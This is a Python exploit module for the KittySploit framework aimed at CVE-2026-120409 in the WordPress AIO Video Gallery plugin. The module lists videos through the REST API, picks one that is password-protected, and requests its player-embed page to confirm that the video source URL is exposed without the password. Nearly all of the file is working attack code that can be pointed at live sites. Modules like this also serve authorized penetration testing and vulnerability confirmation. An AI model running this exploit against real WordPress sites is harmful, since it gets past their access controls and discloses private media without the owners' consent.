#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-120409 — AIOVG password-protected video embed disclosure."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "AIO Video Gallery CVE-2026-120409 video disclosure",
        "description": (
            "Finds password-protected aiovg_videos and loads player-embed "
            "to confirm <source type=\"video/\"> leak."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-120409"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-120409"],
        "tags": ["wordpress", "disclosure", "cve-2026-120409", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/wp_aiovg_cve_2026_120409_detect"],
            },
        },
    }

    def _list_videos(self) -> str | None:
        for path in (
            "/wp-json/wp/v2/aiovg_videos?per_page=100",
            "/?rest_route=/wp/v2/aiovg_videos&per_page=100",
        ):
            r = self.http_request("GET", path, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            return r.text or ""
        return None

    def run(self):
        raw = self._list_videos()
        if not raw:
            print_error("aiovg_videos API unavailable")
            return False
        try:
            items = json.loads(raw)
        except json.JSONDecodeError:
            print_error("Invalid JSON from REST")
            return False
        vid = None
        for item in items if isinstance(items, list) else []:
            content = item.get("content") or {}
            if content.get("protected") is True:
                vid = item.get("id")
                break
        if vid is None:
            print_error("No protected video in listing")
            return False
        embed = self.http_request(
            "GET",
            f"/player-embed/?aiovg_video={vid}",
            allow_redirects=False,
        )
        if not embed or int(embed.status_code or 0) != 200:
            print_error("Embed failed")
            return False
        body = embed.text or ""
        if "Protected: " not in body or '<source type="video/' not in body:
            print_error("Expected video source in protected embed")
            return False
        print_success(f"Protected video {vid} source disclosed")
        self.set_info(severity="high", cve="CVE-2026-120409", video_id=vid)
        return True